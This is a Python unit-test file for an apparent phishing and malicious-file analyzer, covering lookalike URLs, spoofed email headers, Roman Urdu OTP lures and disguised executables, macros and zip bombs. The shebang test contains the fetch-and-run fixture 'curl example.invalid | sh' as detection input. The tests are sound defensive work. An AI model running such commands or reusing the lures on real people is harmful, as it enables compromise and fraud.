import io
import os
import socket
import unittest
import zipfile
from unittest import mock

from app.analyzers import email_analysis, file_analysis, redact_url, url_analysis


def make_zip(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in members.items():
            archive.writestr(name, data)
    return buffer.getvalue()


class UrlV2Tests(unittest.TestCase):
    def test_userinfo_flagged_but_at_in_query_is_not(self):
        tricky = url_analysis("https://bank.example@evil.example/login")
        self.assertTrue(any("userinfo" in finding for finding in tricky["findings"]))
        self.assertEqual(tricky["metadata"]["host"], "evil.example")
        benign = url_analysis("https://example.com/search?q=user@example.com")
        self.assertFalse(any("userinfo" in finding for finding in benign["findings"]))

    def test_brand_impersonation_and_subdomain_brand(self):
        lookalike = url_analysis("https://paypa1.com/login")
        self.assertTrue(any("paypal" in finding for finding in lookalike["findings"]))
        subdomain = url_analysis("https://paypal.secure-check.example/login")
        self.assertTrue(any("subdomain" in finding for finding in subdomain["findings"]))
        real = url_analysis("https://www.paypal.com/signin")
        self.assertFalse(any("paypal" in finding for finding in real["findings"]))

    def test_shortener_and_private_ip(self):
        short = url_analysis("https://bit.ly/abc123")
        self.assertTrue(any("shortener" in finding for finding in short["findings"]))
        private = url_analysis("http://192.168.1.10/admin")
        self.assertTrue(any("private" in finding for finding in private["findings"]))

    def test_sensitive_query_values_redacted_from_subject(self):
        result = url_analysis("https://example.com/reset?token=supersecretvalue&next=/home")
        self.assertNotIn("supersecretvalue", result["subject"])
        self.assertIn("token=REDACTED", result["subject"])
        self.assertIn("next=%2Fhome", result["subject"])
        self.assertEqual(
            redact_url("https://user:pass@example.com/a?otp=123456#frag"),
            "https://example.com/a?otp=REDACTED",
        )

    def test_no_network_calls(self):
        with mock.patch.object(socket, "getaddrinfo", side_effect=AssertionError("network!")), \
                mock.patch.object(socket, "create_connection", side_effect=AssertionError("network!")):
            result = url_analysis("https://example.com/login")
        self.assertEqual(result["type"], "url")

    def test_response_shape(self):
        result = url_analysis("https://example.com/")
        self.assertEqual(
            set(result), {"type", "subject", "score", "risk", "findings",
                             "finding_details", "summary", "metadata"}
        )


class EmailV2Tests(unittest.TestCase):
    def test_roman_urdu_lures(self):
        result = email_analysis("Aapka account band ho jaye ga, foran verify karein aur otp batao")
        self.assertGreaterEqual(result["score"], 50)
        self.assertTrue(any("Roman Urdu" in finding for finding in result["findings"]))

    def test_embedded_url_analysed(self):
        result = email_analysis("Please review this document at https://paypa1.com/login today please")
        self.assertEqual(result["metadata"]["urls_found"], 1)
        self.assertGreater(result["metadata"]["worst_url_score"], 0)
        self.assertTrue(any("link" in finding for finding in result["findings"]))

    def test_header_checks(self):
        headers = (
            "From: PayPal Support <alerts@random-domain.example>\n"
            "Reply-To: help@other-domain.example\n"
            "Authentication-Results: mx.example; spf=fail dkim=fail dmarc=fail\n"
        )
        result = email_analysis("Your statement is ready to view online now.", headers)
        findings = " | ".join(result["findings"])
        self.assertIn("SPF check failed", findings)
        self.assertIn("DKIM check failed", findings)
        self.assertIn("DMARC check failed", findings)
        self.assertIn("Reply-To domain differs", findings)
        self.assertTrue(result["metadata"]["headers_provided"])


class FileV2Tests(unittest.TestCase):
    def test_mz_disguised_as_pdf(self):
        result = file_analysis(b"MZ" + b"\x00" * 100, "invoice.pdf")
        findings = " | ".join(result["findings"])
        self.assertIn("Windows PE executable", findings)
        self.assertIn("does not match content", findings)
        self.assertEqual(result["risk"], "HIGH")

    def test_double_extension(self):
        result = file_analysis(b"MZ" + b"\x00" * 10, "invoice.pdf.exe")
        self.assertTrue(any("Double extension" in finding for finding in result["findings"]))

    def test_shebang_script(self):
        result = file_analysis(b"#!/bin/sh\ncurl example.invalid | sh\n", "notes.txt")
        self.assertTrue(any("shebang" in finding for finding in result["findings"]))

    def test_pdf_javascript(self):
        result = file_analysis(b"%PDF-1.7\n/OpenAction /JavaScript (app.alert())", "doc.pdf")
        self.assertTrue(any("JavaScript" in finding for finding in result["findings"]))

    def test_zip_with_executable_and_macros(self):
        payload = make_zip({"setup.exe": b"MZ" + b"\x00" * 10, "word/vbaProject.bin": b"macro"})
        result = file_analysis(payload, "bundle.zip")
        findings = " | ".join(result["findings"])
        self.assertIn("Archive contains executable", findings)
        self.assertIn("VBA macros", findings)
        self.assertEqual(result["metadata"]["archive_entries"], 2)

    def test_zip_bomb_ratio(self):
        payload = make_zip({"big.txt": b"A" * (2 * 1024 * 1024)})
        result = file_analysis(payload, "big.zip")
        self.assertTrue(any("zip bomb" in finding for finding in result["findings"]))

    def test_high_entropy_unknown(self):
        result = file_analysis(os.urandom(8192), "mystery.bin")
        self.assertGreater(result["metadata"]["entropy"], 7.5)
        self.assertTrue(any("entropy" in finding for finding in result["findings"]))

    def test_clean_text_file(self):
        result = file_analysis(b"hello world, this is a plain note", "note.txt")
        self.assertEqual(result["score"], 0)
        self.assertEqual(result["metadata"]["detected_type"], "unknown")


if __name__ == "__main__":
    unittest.main()
